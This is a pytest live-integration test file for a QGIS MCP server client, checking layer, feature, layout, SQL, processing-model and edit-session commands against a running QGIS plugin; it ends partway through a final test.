import json
import os
import shutil
import sys
import time
import uuid

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from conftest import LIVE_PORT

from qgis_mcp.client import QgisMCPClient

# --- Fixtures ---


@pytest.fixture(scope="module")
def client():
    c = QgisMCPClient(port=LIVE_PORT)
    if not c.connect():
        pytest.skip(f"QGIS MCP Server is not running on localhost:{LIVE_PORT}")
    yield c
    c.disconnect()


@pytest.fixture(scope="module")
def setup_test_data(client):
    """Creates a temporary memory layer with 5 point features for testing."""
    layer_name = f"test_layer_{uuid.uuid4().hex[:8]}"

    setup_code = f"""
from qgis.core import QgsVectorLayer, QgsFeature, QgsGeometry, QgsPointXY, QgsProject

layer = QgsVectorLayer(
    "Point?crs=epsg:4326&field=id:integer&field=name:string&field=value:double",
    "{layer_name}", "memory")
assert layer.isValid(), "Failed to create memory layer"

pr = layer.dataProvider()
features = []
for i in range(5):
    f = QgsFeature()
    f.setGeometry(QgsGeometry.fromPointXY(QgsPointXY(i * 10, i * 5)))
    f.setAttributes([i, f"Feature {{i}}", float(i * 100)])
    features.append(f)

pr.addFeatures(features)
QgsProject.instance().addMapLayer(layer)
print(layer.id())
"""

    result = client.send_command("execute_code", {"code": setup_code})
    assert result.get("status") == "success", f"Failed to setup test data: {result}"

    # Find the layer we just created
    timeout = 5
    start_time = time.time()
    target_layer = None

    while time.time() - start_time < timeout:
        layers_resp = client.send_command("get_layers")
        layers = layers_resp.get("result", {}).get("layers", [])
        target_layer = next((lyr for lyr in layers if lyr["name"] == layer_name), None)
        if target_layer:
            break
        time.sleep(0.3)

    assert target_layer is not None, f"Test layer '{layer_name}' not found"

    yield target_layer["id"]

    # Cleanup
    client.send_command("remove_layer", {"layer_id": target_layer["id"]})


# --- Basic connectivity tests ---


def test_ping(client):
    resp = client.send_command("ping")
    assert resp == {"status": "success", "result": {"pong": True}}


def test_get_qgis_info(client):
    resp = client.send_command("get_qgis_info")
    assert resp["status"] == "success"
    assert "qgis_version" in resp["result"]


# --- Layer tests ---


def test_get_layers_basic(client, setup_test_data):
    resp = client.send_command("get_layers")
    assert resp["status"] == "success"
    result = resp["result"]
    assert "layers" in result
    assert "total_count" in result
    assert result["total_count"] > 0
    ids = [lyr["id"] for lyr in result["layers"]]
    assert setup_test_data in ids


def test_get_layers_pagination(client, setup_test_data):
    resp = client.send_command("get_layers", {"limit": 1, "offset": 0})
    assert resp["status"] == "success"
    result = resp["result"]
    assert len(result["layers"]) <= 1
    assert result["total_count"] >= 1


# --- Feature tests (Phase 1C: flattened features) ---


def test_feature_limit(client, setup_test_data):
    resp = client.send_command(
        "get_layer_features", {"layer_id": setup_test_data, "limit": 3, "include_geometry": False}
    )
    assert resp["status"] == "success"
    features = resp["result"]["features"]
    assert len(features) == 3
    # Phase 1C: features are flat dicts with _fid
    assert "_fid" in features[0]
    assert "id" in features[0]  # direct attribute, not nested


def test_feature_offset(client, setup_test_data):
    resp = client.send_command(
        "get_layer_features",
        {
            "layer_id": setup_test_data,
            "limit": 2,
            "offset": 3,
        },
    )
    assert resp["status"] == "success"
    features = resp["result"]["features"]
    assert len(features) == 2


def test_feature_expression_filter(client, setup_test_data):
    resp = client.send_command(
        "get_layer_features",
        {
            "layer_id": setup_test_data,
            "expression": "id >= 3",
            "limit": 10,
        },
    )
    assert resp["status"] == "success"
    features = resp["result"]["features"]
    assert len(features) == 2  # Features with id 3 and 4
    # Phase 1C: attributes at top level
    for f in features:
        assert f["id"] >= 3


def test_geometry_exclusion(client, setup_test_data):
    resp = client.send_command("get_layer_features", {"layer_id": setup_test_data, "limit": 1})
    feature = resp["result"]["features"][0]
    assert "_geometry" not in feature
    assert feature["id"] is not None


def test_geometry_inclusion(client, setup_test_data):
    resp = client.send_command(
        "get_layer_features", {"layer_id": setup_test_data, "limit": 1, "include_geometry": True}
    )
    feature = resp["result"]["features"][0]
    assert "_geometry" in feature
    assert feature["_geometry"]["type"] is not None


def test_feature_response_no_redundant_fields(client, setup_test_data):
    """Phase 1B: get_layer_features should NOT include layer_id, layer_name, geometry_included."""
    resp = client.send_command(
        "get_layer_features",
        {
            "layer_id": setup_test_data,
            "limit": 1,
        },
    )
    result = resp["result"]
    assert "layer_id" not in result
    assert "layer_name" not in result
    assert "geometry_included" not in result
    assert "features" in result
    assert "fields" in result
    assert "feature_count" in result


# --- Field statistics ---


def test_field_statistics_numeric(client, setup_test_data):
    resp = client.send_command(
        "get_field_statistics", {"layer_id": setup_test_data, "field_name": "value"}
    )
    assert resp["status"] == "success"
    result = resp["result"]
    assert result["is_numeric"] is True
    assert "mean" in result
    assert "min" in result
    assert "max" in result
    assert "count" in result
    # Phase 1B: no layer_id/field_name in response
    assert "layer_id" not in result
    assert "field_name" not in result


def test_field_statistics_string(client, setup_test_data):
    resp = client.send_command(
        "get_field_statistics", {"layer_id": setup_test_data, "field_name": "name"}
    )
    assert resp["status"] == "success"
    result = resp["result"]
    assert result["is_numeric"] is False
    assert "count" in result


def test_field_statistics_invalid_field(client, setup_test_data):
    resp = client.send_command(
        "get_field_statistics", {"layer_id": setup_test_data, "field_name": "nonexistent_field"}
    )
    assert resp["status"] == "error"


# --- Visibility ---


def test_set_layer_visibility(client, setup_test_data):
    # Hide
    resp = client.send_command(
        "set_layer_visibility", {"layer_id": setup_test_data, "visible": False}
    )
    assert resp["status"] == "success"
    assert resp["result"]["visible"] is False
    # Phase 1B: no layer_id in response
    assert "layer_id" not in resp["result"]

    # Show again
    resp = client.send_command(
        "set_layer_visibility", {"layer_id": setup_test_data, "visible": True}
    )
    assert resp["status"] == "success"
    assert resp["result"]["visible"] is True


# --- Canvas extent ---


def test_get_canvas_extent(client):
    resp = client.send_command("get_canvas_extent")
    assert resp["status"] == "success"
    result = resp["result"]
    assert "xmin" in result
    assert "ymin" in result
    assert "xmax" in result
    assert "ymax" in result
    assert "crs" in result


def test_set_canvas_extent(client):
    resp = client.send_command("set_canvas_extent", {"xmin": 0, "ymin": 0, "xmax": 10, "ymax": 10})
    assert resp["status"] == "success"
    assert "extent" in resp["result"]


# --- Layer info / schema ---


def test_get_layer_info(client, setup_test_data):
    resp = client.send_command("get_layer_info", {"layer_id": setup_test_data})
    assert resp["status"] == "success"
    result = resp["result"]
    assert result["id"] == setup_test_data
    assert "crs" in result
    assert "fields" in result
    assert "feature_count" in result


def test_get_layer_schema(client, setup_test_data):
    resp = client.send_command("get_layer_schema", {"layer_id": setup_test_data})
    assert resp["status"] == "success"
    result = resp["result"]
    # Phase 1B: no layer_id/layer_name in response
    assert "layer_id" not in result
    assert "layer_name" not in result
    field_names = [f["name"] for f in result["fields"]]
    assert "id" in field_names
    assert "name" in field_names
    assert "value" in field_names


# --- Batch commands ---


def test_batch_commands(client, setup_test_data):
    resp = client.send_command(
        "batch",
        {
            "commands": [
                {"type": "ping", "params": {}},
                {"type": "get_layers", "params": {"limit": 5}},
            ]
        },
    )
    assert resp["status"] == "success"
    results = resp["result"]
    assert len(results) == 2
    assert results[0]["status"] == "success"
    assert results[0]["result"]["pong"] is True
    assert results[1]["status"] == "success"


@pytest.mark.skipif(
    not os.environ.get("QGIS_MCP_TOKEN", "").strip(),
    reason="Set QGIS_MCP_TOKEN (matching the running plugin) to test token auth",
)
def test_batch_under_token_auth(client, setup_test_data):
    """Regression: with token auth ON, batched sub-commands must still run.

    The client attaches the token to the outer batch command only; the plugin
    authenticates that command, then dispatches each sub-command internally
    without re-authenticating. A regression here would reject every sub-command
    with "Authentication failed".
    """
    resp = client.send_command(
        "batch",
        {
            "commands": [
                {"type": "ping", "params": {}},
                {"type": "get_layers", "params": {"limit": 5}},
            ]
        },
    )
    assert resp["status"] == "success"
    results = resp["result"]
    assert len(results) == 2
    assert all(r["status"] == "success" for r in results)


# --- Phase 1B: remove_layer and zoom_to_layer return {"ok": True} ---


def test_zoom_to_layer(client, setup_test_data):
    resp = client.send_command("zoom_to_layer", {"layer_id": setup_test_data})
    assert resp["status"] == "success"
    assert resp["result"] == {"ok": True}


# --- Phase 2: New tools (live QGIS) ---


def test_create_memory_layer(client):
    resp = client.send_command(
        "create_memory_layer",
        {
            "name": f"test_mem_{uuid.uuid4().hex[:6]}",
            "geometry_type": "Point",
            "crs": "EPSG:4326",
            "fields": [{"name": "id", "type": "integer"}, {"name": "label", "type": "string"}],
        },
    )
    assert resp["status"] == "success"
    result = resp["result"]
    assert "id" in result
    assert result["feature_count"] == 0
    # Cleanup
    client.send_command("remove_layer", {"layer_id": result["id"]})


def test_add_and_delete_features(client, setup_test_data):
    # Add 2 features
    resp = client.send_command(
        "add_features",
        {
            "layer_id": setup_test_data,
            "features": [
                {
                    "attributes": {"id": 10, "name": "Added1", "value": 999.0},
                    "geometry_wkt": "POINT(50 25)",
                },
                {
                    "attributes": {"id": 11, "name": "Added2", "value": 888.0},
                    "geometry_wkt": "POINT(60 30)",
                },
            ],
        },
    )
    assert resp["status"] == "success"
    assert resp["result"]["added"] == 2

    # Verify
    resp = client.send_command(
        "get_layer_features",
        {
            "layer_id": setup_test_data,
            "expression": "id >= 10",
            "limit": 10,
        },
    )
    assert resp["status"] == "success"
    assert len(resp["result"]["features"]) == 2

    # Delete by expression
    resp = client.send_command(
        "delete_features",
        {
            "layer_id": setup_test_data,
            "expression": "id >= 10",
        },
    )
    assert resp["status"] == "success"
    assert resp["result"]["deleted"] == 2


def test_add_features_rejects_bad_input(client, setup_test_data):
    """Bad feature dicts must error, not silently create null-geometry features."""
    before = client.send_command("get_layer_features", {"layer_id": setup_test_data, "limit": 1})
    assert before["status"] == "success"

    bad_cases = [
        # Wrong geometry key (issue #24): used to add a null-geometry feature
        [{"attributes": {"id": 90}, "geometry": "POINT(1 2)"}],
        # Unknown field name: used to be dropped silently
        [{"attributes": {"nosuchfield": 1}, "geometry_wkt": "POINT(1 2)"}],
        # Unparseable WKT: used to add a null-geometry feature
        [{"attributes": {"id": 91}, "geometry_wkt": "NOT WKT AT ALL"}],
    ]
    for features in bad_cases:
        resp = client.send_command(
            "add_features", {"layer_id": setup_test_data, "features": features}
        )
        assert resp["status"] == "error", features

    # A batch with one bad feature adds nothing
    resp = client.send_command(
        "add_features",
        {
            "layer_id": setup_test_data,
            "features": [
                {"attributes": {"id": 92}, "geometry_wkt": "POINT(1 2)"},
                {"attributes": {"id": 93}, "geometry_wkt": "bogus"},
            ],
        },
    )
    assert resp["status"] == "error"
    resp = client.send_command(
        "get_layer_features",
        {"layer_id": setup_test_data, "expression": "id >= 90", "limit": 10},
    )
    assert resp["status"] == "success"
    assert resp["result"]["features"] == []


def test_update_features_rejects_bad_input(client, setup_test_data):
    """Bad update dicts must error instead of reporting a no-op as success."""
    resp = client.send_command("get_layer_features", {"layer_id": setup_test_data, "limit": 1})
    fid = resp["result"]["features"][0]["_fid"]

    bad_cases = [
        # Unknown field name: used to be dropped silently
        [{"fid": fid, "attributes": {"nosuchfield": 1}}],
        # fid that isn't in the layer: changeAttributeValues ignores it and returns True
        [{"fid": 10**9, "attributes": {"name": "ghost"}}],
        # update_features has never supported geometry; saying so beats ignoring it
        [{"fid": fid, "geometry_wkt": "POINT(1 2)", "attributes": {"name": "x"}}],
        # Missing fid used to raise a bare KeyError
        [{"attributes": {"name": "x"}}],
    ]
    for updates in bad_cases:
        resp = client.send_command(
            "update_features", {"layer_id": setup_test_data, "updates": updates}
        )
        assert resp["status"] == "error", updates


def test_update_features(client, setup_test_data):
    # Get first feature's fid
    resp = client.send_command(
        "get_layer_features",
        {
            "layer_id": setup_test_data,
            "limit": 1,
        },
    )
    fid = resp["result"]["features"][0]["_fid"]
    old_name = resp["result"]["features"][0]["name"]

    # Update it
    resp = client.send_command(
        "update_features",
        {
            "layer_id": setup_test_data,
            "updates": [{"fid": fid, "attributes": {"name": "UpdatedName"}}],
        },
    )
    assert resp["status"] == "success"
    assert resp["result"]["updated"] == 1

    # Verify
    resp = client.send_command(
        "get_layer_features",
        {
            "layer_id": setup_test_data,
            "expression": "\"name\" = 'UpdatedName'",
            "limit": 1,
        },
    )
    assert len(resp["result"]["features"]) == 1

    # Restore
    client.send_command(
        "update_features",
        {"layer_id": setup_test_data, "updates": [{"fid": fid, "attributes": {"name": old_name}}]},
    )


def test_select_and_clear(client, setup_test_data):
    # Select by expression
    resp = client.send_command(
        "select_features",
        {
            "layer_id": setup_test_data,
            "expression": "id < 3",
        },
    )
    assert resp["status"] == "success"
    assert resp["result"]["selected"] == 3  # ids 0, 1, 2

    # Get selection
    resp = client.send_command(
        "get_selection",
        {
            "layer_id": setup_test_data,
        },
    )
    assert resp["status"] == "success"
    assert resp["result"]["count"] == 3

    # Clear
    resp = client.send_command(
        "clear_selection",
        {
            "layer_id": setup_test_data,
        },
    )
    assert resp["status"] == "success"
    assert resp["result"]["ok"] is True

    # Verify cleared
    resp = client.send_command(
        "get_selection",
        {
            "layer_id": setup_test_data,
        },
    )
    assert resp["result"]["count"] == 0


def test_find_layer(client, setup_test_data):
    # Get the layer name first
    resp = client.send_command("get_layers")
    layers = resp["result"]["layers"]
    test_layer = next(lyr for lyr in layers if lyr["id"] == setup_test_data)
    assert test_layer["name"]  # ensure layer has a name

    # Find by substring
    resp = client.send_command("find_layer", {"name_pattern": "test_layer"})
    assert resp["status"] == "success"
    assert resp["result"]["count"] >= 1
    found_ids = [lyr["id"] for lyr in resp["result"]["layers"]]
    assert setup_test_data in found_ids


def test_list_processing_algorithms(client):
    resp = client.send_command("list_processing_algorithms", {"search": "buffer"})
    assert resp["status"] == "success"
    assert resp["result"]["count"] >= 1
    ids = [a["id"] for a in resp["result"]["algorithms"]]
    assert any("buffer" in aid.lower() for aid in ids)


def test_get_algorithm_help(client):
    resp = client.send_command("get_algorithm_help", {"algorithm_id": "native:buffer"})
    assert resp["status"] == "success"
    result = resp["result"]
    assert result["id"] == "native:buffer"
    assert "parameters" in result
    assert len(result["parameters"]) > 0


def test_list_layouts(client):
    resp = client.send_command("list_layouts")
    assert resp["status"] == "success"
    assert "layouts" in resp["result"]
    assert "count" in resp["result"]


def test_render_map_base64(client):
    resp = client.send_command("render_map_base64", {"width": 400, "height": 300})
    assert resp["status"] == "success"
    result = resp["result"]
    assert "base64_data" in result
    assert result["mime_type"] == "image/png"
    assert len(result["base64_data"]) > 100  # non-trivial image


# --- Edge cases ---


def test_invalid_layer_id(client):
    resp = client.send_command(
        "get_layer_features", {"layer_id": "nonexistent_layer_id", "limit": 1}
    )
    assert resp["status"] == "error"


def test_invalid_expression(client, setup_test_data):
    resp = client.send_command(
        "get_layer_features",
        {
            "layer_id": setup_test_data,
            "expression": "INVALID SYNTAX !!!",
            "limit": 1,
        },
    )
    # QGIS 4.0 silently returns 0 features for invalid expressions
    # instead of raising an error (QGIS 3.x returned error).
    assert resp["status"] in ("error", "success")
    if resp["status"] == "success":
        assert len(resp["result"]["features"]) == 0


def test_large_data_buffer(client):
    large_string_code = """
data = "X" * 100000
print(data)
"""
    resp = client.send_command("execute_code", {"code": large_string_code}, timeout=60)
    assert resp["status"] == "success"
    assert len(resp["result"]["stdout"]) >= 100000


def test_raster_info_no_redundant_fields(client, setup_test_data):
    """Phase 1B: get_raster_info stripped layer_id and name (tested via vector error)."""
    resp = client.send_command("get_raster_info", {"layer_id": setup_test_data})
    # Our test layer is vector, so this should error
    assert resp["status"] == "error"


# --- Phase 8: layout/atlas authoring, query & management ---


def test_layout_build_and_inspect(client):
    name = f"layout_{uuid.uuid4().hex[:8]}"
    assert client.send_command("create_layout", {"name": name})["status"] == "success"
    assert (
        client.send_command(
            "add_layout_map", {"layout_name": name, "x": 10, "y": 10, "width": 100, "height": 80}
        )["status"]
        == "success"
    )
    assert (
        client.send_command("add_layout_label", {"layout_name": name, "text": "Title"})["status"]
        == "success"
    )
    assert client.send_command("add_layout_legend", {"layout_name": name})["status"] == "success"
    assert client.send_command("add_layout_scalebar", {"layout_name": name})["status"] == "success"

    info = client.send_command("get_layout_info", {"layout_name": name})
    assert info["status"] == "success"
    types = {it["type"] for it in info["result"]["items"]}
    assert "QgsLayoutItemMap" in types
    assert "QgsLayoutItemLabel" in types

    # cleanup
    assert client.send_command("remove_layout", {"layout_name": name})["status"] == "success"


def test_cartography_layout_fits_its_page(client, setup_test_data):
    """#79: items were placed for a page size that was never set, partly off the page."""
    name = f"layout_{uuid.uuid4().hex[:8]}"
    long_name = "a layer name far too long to fit in the legend strip of any page"

    def create(**params):
        return client.send_command("create_cartography_layout", {"layout_name": name, **params})

    layer = None
    try:
        for width, height in ((297, 210), (210, 297), (420, 297)):
            resp = create(title="T", subtitle="S", source="C", page_width=width, page_height=height)
            assert resp["status"] == "success", resp
            assert set(resp["result"]["items"]) == {
                "map",
                "title",
                "subtitle",
                "north_arrow",
                "scalebar",
                "source",
                "legend",
            }
            items = client.send_command("get_layout_info", {"layout_name": name})["result"]["items"]
            page = next(i for i in items if i["type"] == "QgsLayoutItemPage")
            assert (page["width"], page["height"]) == (width, height)
            for item in items:
                assert item["x"] >= 0 and item["x"] + item["width"] <= width + 0.1, item
                assert item["y"] >= 0 and item["y"] + item["height"] <= height + 0.1, item
            duplicate = create()
            assert duplicate["status"] == "error", "an existing layout must be left alone"
            assert (
                client.send_command("remove_layout", {"layout_name": name})["status"] == "success"
            )

        layer = client.send_command(
            "create_memory_layer", {"name": long_name, "geometry_type": "Point"}
        )["result"]["id"]
        assert "The legend needs" in create()["result"]["warnings"][0]
        client.send_command("remove_layout", {"layout_name": name})
        bare = create(legend_width=0)["result"]
        assert set(bare["items"]) == {"map", "north_arrow", "scalebar"}
        assert "warnings" not in bare
        client.send_command("remove_layout", {"layout_name": name})

        # Refused, or failing half-way: no layout is left behind.
        assert "Use a larger page" in create(page_width=60, page_height=60)["message"]
        assert create(title=5)["status"] == "error"
        for bad in ("abc", float("nan"), float("inf")):
            refused = create(page_width=bad)
            assert "page_width must be a number of mm" in refused["message"]
            assert "internal" not in refused
        layouts = client.send_command("list_layouts")["result"]["layouts"]
        assert name not in [entry["name"] for entry in layouts]
    finally:
        client.send_command("remove_layout", {"layout_name": name})
        if layer:
            client.send_command("remove_layer", {"layer_id": layer})


def test_exported_layout_session_replays(client):
    """#90: the replay links the scale bar to its own map, not the recorded one."""
    name = f"layout_{uuid.uuid4().hex[:8]}"
    client.send_command("export_session", {"clear": True})
    try:
        made = client.send_command("create_cartography_layout", {"layout_name": name})["result"]
        bar = {"layout_name": name, "map_item_id": made["items"]["map"]}
        assert client.send_command("add_layout_scalebar", bar)["status"] == "success"
        script = client.send_command("export_session")["result"]["script"]
        client.send_command("remove_layout", {"layout_name": name})

        replay = client.send_command("execute_code", {"code": script})["result"]
        assert replay["executed"], replay
        info = client.send_command("get_layout_info", {"layout_name": name})["result"]
        bars = [i for i in info["items"] if i["type"] == "QgsLayoutItemScaleBar"]
        assert len(bars) == 2
    finally:
        client.send_command("remove_layout", {"layout_name": name})


def test_layout_table(client, setup_test_data):
    name = f"layout_{uuid.uuid4().hex[:8]}"
    client.send_command("create_layout", {"name": name})
    resp = client.send_command(
        "add_layout_table", {"layout_name": name, "layer_id": setup_test_data}
    )
    assert resp["status"] == "success"
    client.send_command("remove_layout", {"layout_name": name})


def test_configure_atlas(client, setup_test_data):
    name = f"layout_{uuid.uuid4().hex[:8]}"
    client.send_command("create_layout", {"name": name})
    client.send_command(
        "add_layout_map", {"layout_name": name, "x": 10, "y": 10, "width": 100, "height": 80}
    )
    resp = client.send_command(
        "configure_atlas", {"layout_name": name, "coverage_layer": setup_test_data}
    )
    assert resp["status"] == "success"
    assert resp["result"]["count"] == 5
    client.send_command("remove_layout", {"layout_name": name})


def test_execute_sql_inline(client, setup_test_data):
    layers_resp = client.send_command("get_layers")
    layer = next(lyr for lyr in layers_resp["result"]["layers"] if lyr["id"] == setup_test_data)
    query = f'select count(*) as n from "{layer["name"]}"'
    resp = client.send_command("execute_sql", {"query": query})
    assert resp["status"] == "success"
    assert resp["result"]["rows"][0]["n"] == 5


def test_evaluate_expression(client, setup_test_data):
    resp = client.send_command("evaluate_expression", {"expression": "1 + 41"})
    assert resp["status"] == "success"
    assert resp["result"]["result"] == 42


def test_evaluate_expression_aggregate(client, setup_test_data):
    layers_resp = client.send_command("get_layers")
    layer = next(lyr for lyr in layers_resp["result"]["layers"] if lyr["id"] == setup_test_data)
    expr = f"aggregate('{layer['name']}', 'sum', \"value\")"
    resp = client.send_command("evaluate_expression", {"expression": expr})
    assert resp["status"] == "success"
    assert resp["result"]["result"] == 1000.0  # 0+100+200+300+400


def test_identify_features(client, setup_test_data):
    # feature 0 is at (0, 0)
    resp = client.send_command(
        "identify_features",
        {"point": [0.0, 0.0], "tolerance": 1.0, "layer_ids": [setup_test_data]},
    )
    assert resp["status"] == "success"
    assert resp["result"]["results"][0]["count"] >= 1


def test_duplicate_layer(client, setup_test_data):
    resp = client.send_command(
        "duplicate_layer", {"layer_id": setup_test_data, "new_name": "dup_test"}
    )
    assert resp["status"] == "success"
    new_id = resp["result"]["output_layer_id"]
    assert new_id != setup_test_data
    client.send_command("remove_layer", {"layer_id": new_id})


def test_set_layer_order(client, setup_test_data):
    resp = client.send_command("set_layer_order", {"layer_ids": [setup_test_data]})
    assert resp["status"] == "success"


def test_execute_sql_ignores_non_vector_layers(client, setup_test_data):
    """A loaded raster must not invalidate the virtual layer (default source list)."""
    import tempfile

    tif = os.path.join(tempfile.gettempdir(), f"sqltest_{uuid.uuid4().hex[:8]}.tif")
    resp = client.send_command(
        "execute_processing",
        {
            "algorithm": "native:createconstantrasterlayer",
            "parameters": {
                "EXTENT": "0,4,44,48 [EPSG:4326]",
                "TARGET_CRS": "EPSG:4326",
                "PIXEL_SIZE": 0.5,
                "NUMBER": 1,
                "OUTPUT": tif,
            },
        },
    )
    assert resp["status"] == "success"
    add = client.send_command("add_raster_layer", {"path": tif, "name": "sqltest_raster"})
    assert add["status"] == "success"
    raster_id = add["result"]["id"]
    try:
        layers_resp = client.send_command("get_layers")
        layer = next(lyr for lyr in layers_resp["result"]["layers"] if lyr["id"] == setup_test_data)
        resp = client.send_command(
            "execute_sql", {"query": f'select count(*) as n from "{layer["name"]}"'}
        )
        assert resp["status"] == "success", resp.get("message")
        assert resp["result"]["rows"][0]["n"] == 5

        # An explicitly requested raster is a hard error, not a silent skip.
        resp = client.send_command("execute_sql", {"query": "select 1", "layers": [raster_id]})
        assert resp["status"] == "error"
        assert "not a vector layer" in resp["message"]
    finally:
        client.send_command("remove_layer", {"layer_id": raster_id})


def test_layer_extent_empty_layer_is_json_safe(client):
    """An empty layer has a NaN extent - it must serialise as null, not NaN."""
    resp = client.send_command(
        "create_memory_layer",
        {"name": f"empty_{uuid.uuid4().hex[:8]}", "geometry_type": "Point", "crs": "EPSG:4326"},
    )
    assert resp["status"] == "success"
    layer_id = resp["result"]["id"]
    try:
        resp = client.send_command("get_layer_extent", {"layer_id": layer_id})
        assert resp["status"] == "success"
        assert resp["result"]["empty"] is True
        assert resp["result"]["xmin"] is None

        # A single point is a real (zero-area) extent, not an empty one.
        client.send_command(
            "add_features",
            {"layer_id": layer_id, "features": [{"geometry_wkt": "POINT(1 45)"}]},
        )
        resp = client.send_command("get_layer_extent", {"layer_id": layer_id})
        assert resp["status"] == "success"
        assert resp["result"].get("empty") is None
        assert resp["result"]["xmin"] == 1.0
        assert resp["result"]["ymax"] == 45.0
    finally:
        client.send_command("remove_layer", {"layer_id": layer_id})


def test_field_calculator_string_length_reports_no_units(client):
    """length("name") counts characters; only a geometry length gets CRS units."""
    resp = client.send_command(
        "create_memory_layer",
        {
            "name": f"calc_{uuid.uuid4().hex[:8]}",
            "geometry_type": "LineString",
            "crs": "EPSG:4326",
            "fields": [{"name": "name", "type": "string"}],
        },
    )
    layer_id = resp["result"]["id"]
    try:
        client.send_command(
            "add_features",
            {
                "layer_id": layer_id,
                "features": [
                    {"attributes": {"name": "abcd"}, "geometry_wkt": "LINESTRING(0 0, 3 4)"}
                ],
            },
        )
        cases = [
            ('length("name")', False),
            ('length(upper("name")) + 1', False),
            ("length($geometry)", True),
            ("round(area(buffer($geometry, 1)), 2)", True),
            ('CASE WHEN length("name") > 2 THEN perimeter($geometry) END', True),
        ]
        for i, (expression, geometric) in enumerate(cases):
            resp = client.send_command(
                "field_calculator",
                {"layer_id": layer_id, "field_name": f"f{i}", "expression": expression},
            )
            assert resp["status"] == "success", resp
            units = resp["result"].get("measurement", {}).get("planimetric_units")
            assert (units == "degrees") is geometric, (expression, resp["result"])
    finally:
        client.send_command("remove_layer", {"layer_id": layer_id})


def test_run_model_defaults_destination_parameters(client, setup_test_data):
    """Omitting a model's sink parameter must not abort the run."""
    name = f"livemodel_{uuid.uuid4().hex[:6]}"
    resp = client.send_command(
        "create_processing_model",
        {
            "name": name,
            "inputs": [{"name": "src", "type": "vector"}],
            "steps": [
                {
                    "id": "buf",
                    "algorithm": "native:buffer",
                    "parameters": {"INPUT": "@src", "DISTANCE": 0.1},
                }
            ],
        },
    )
    assert resp["status"] == "success", resp.get("message")
    model_name = resp["result"]["name"]
    model_path = resp["result"]["path"]
    try:
        resp = client.send_command(
            "run_model", {"model": f"model:{model_name}", "parameters": {"src": setup_test_data}}
        )
        assert resp["status"] == "success", resp.get("message")
    finally:
        # The model file lands in the QGIS profile's models folder; without
        # this, every live run leaves one behind and they pile up.
        client.send_command(
            "execute_code",
            {
                "code": (
                    f"import os\nos.remove(r'{model_path}')\n"
                    "from qgis.core import QgsApplication\n"
                    "QgsApplication.processingRegistry().providerById('model').refreshAlgorithms()"
                )
            },
        )


def test_model_expression_formula_and_declared_output_name(client, tmp_path):
    """'=$area' reaches the field calculator per feature (#56), and the declared
    output name writes the requested file instead of a temporary layer (#57)."""
    layer = client.send_command(
        "create_memory_layer",
        {"name": "sq", "geometry_type": "Polygon", "crs": "EPSG:3857"},
    )["result"]["id"]
    client.send_command(
        "add_features",
        {"layer_id": layer, "features": [{"geometry_wkt": "POLYGON((0 0,10 0,10 10,0 10,0 0))"}]},
    )
    resp = client.send_command(
        "create_processing_model",
        {
            "name": f"livemodel_{uuid.uuid4().hex[:6]}",
            "inputs": [{"name": "INPUT", "type": "vector"}],
            "steps": [
                {
                    "id": "s1",
                    "algorithm": "native:fieldcalculator",
                    "parameters": {"INPUT": "@INPUT", "FIELD_NAME": "a", "FORMULA": "=$area"},
                }
            ],
            "outputs": [{"name": "FancyOut", "from_step": "s1", "from_output": "OUTPUT"}],
        },
    )
    assert resp["status"] == "success", resp.get("message")
    model_name, model_path = resp["result"]["name"], resp["result"]["path"]
    out = str(tmp_path / "out.gpkg")
    try:
        resp = client.send_command(
            "run_model",
            {
                "model": f"model:{model_name}",
                "parameters": {"INPUT": layer, "FancyOut": out},
                "ellipsoid": "NONE",
            },
        )
        assert resp["status"] == "success", resp.get("message")
        check = client.send_command(
            "execute_code",
            {
                "code": (
                    "from qgis.core import QgsVectorLayer\n"
                    f"print([f['a'] for f in QgsVectorLayer(r'{out}').getFeatures()])"
                )
            },
        )
        assert check["result"]["stdout"].strip() == "[100.0]", check
    finally:
        client.send_command("remove_layer", {"layer_id": layer})
        client.send_command(
            "execute_code",
            {
                "code": (
                    f"import os\nos.remove(r'{model_path}')\n"
                    "from qgis.core import QgsApplication\n"
                    "QgsApplication.processingRegistry().providerById('model').refreshAlgorithms()"
                )
            },
        )


# --- Edit sessions, geometry writes, raster style, connections ---


def test_edit_session_buffers_then_rolls_back(client, setup_test_data):
    """Writes made inside a session must be undoable and discardable."""
    layer_id = setup_test_data
    assert client.send_command("start_editing", {"layer_id": layer_id})["status"] == "success"
    try:
        added = client.send_command(
            "add_features",
            {"layer_id": layer_id, "features": [{"attributes": {"name": "buffered"}}]},
        )
        assert added["result"]["buffered"] is True

        status = client.send_command("get_edit_status", {"layer_id": layer_id})["result"]
        assert status["editable"] is True
        assert status["pending"]["added"] == 1
        assert status["can_undo"] is True

        undone = client.send_command("undo_edits", {"layer_id": layer_id})["result"]
        assert undone["undone"] == 1
        assert undone["can_redo"] is True
        redone = client.send_command("redo_edits", {"layer_id": layer_id})["result"]
        assert redone["redone"] == 1
    finally:
        rolled = client.send_command("rollback_edits", {"layer_id": layer_id})
        assert rolled["status"] == "success"
    # The 5 fixture features survive; the buffered one does not.
    feats = client.send_command("get_layer_features", {"layer_id": layer_id, "limit": 50})
    assert len(feats["result"]["features"]) == 5


def test_commit_edits_persists(client, setup_test_data):
    layer_id = setup_test_data
    client.send_command("start_editing", {"layer_id": layer_id})
    client.send_command(
        "add_features", {"layer_id": layer_id, "features": [{"attributes": {"name": "kept"}}]}
    )
    assert client.send_command("commit_edits", {"layer_id": layer_id})["status"] == "success"
    try:
        feats = client.send_command(
            "get_layer_features", {"layer_id": layer_id, "expression": "\"name\" = 'kept'"}
        )
        assert len(feats["result"]["features"]) == 1
        # Session is closed, so a second commit is an error rather than a no-op.
        assert client.send_command("commit_edits", {"layer_id": layer_id})["status"] == "error"
    finally:
        client.send_command(
            "delete_features", {"layer_id": layer_id, "expression": "\"name\" = 'kept'"}
        )


def test_update_feature_geometry_without_session(client, setup_test_data):
    layer_id = setup_test_data
    feats = client.send_command(
        "get_layer_features", {"layer_id": layer_id, "limit": 1, "include_geometry": True}
    )
    fid = feats["result"]["features"][0]["_fid"]
    resp = client.send_command(
        "update_feature_geometry",
        {"layer_id": layer_id, "updates": [{"fid": fid, "geometry_wkt": "POINT(7 8)"}]},
    )
    assert resp["result"] == {"updated": 1, "buffered": False}
    moved = client.send_command(
        "get_layer_features",
        {"layer_id": layer_id, "expression": f"$id = {fid}", "include_geometry": True},
    )
    # Point geometry comes back as a dict with a `wkt` key (polygons/lines get a summary)
    assert "7 8" in moved["result"]["features"][0]["_geometry"]["wkt"].replace("(", " ")

    bad = client.send_command(
        "update_feature_geometry",
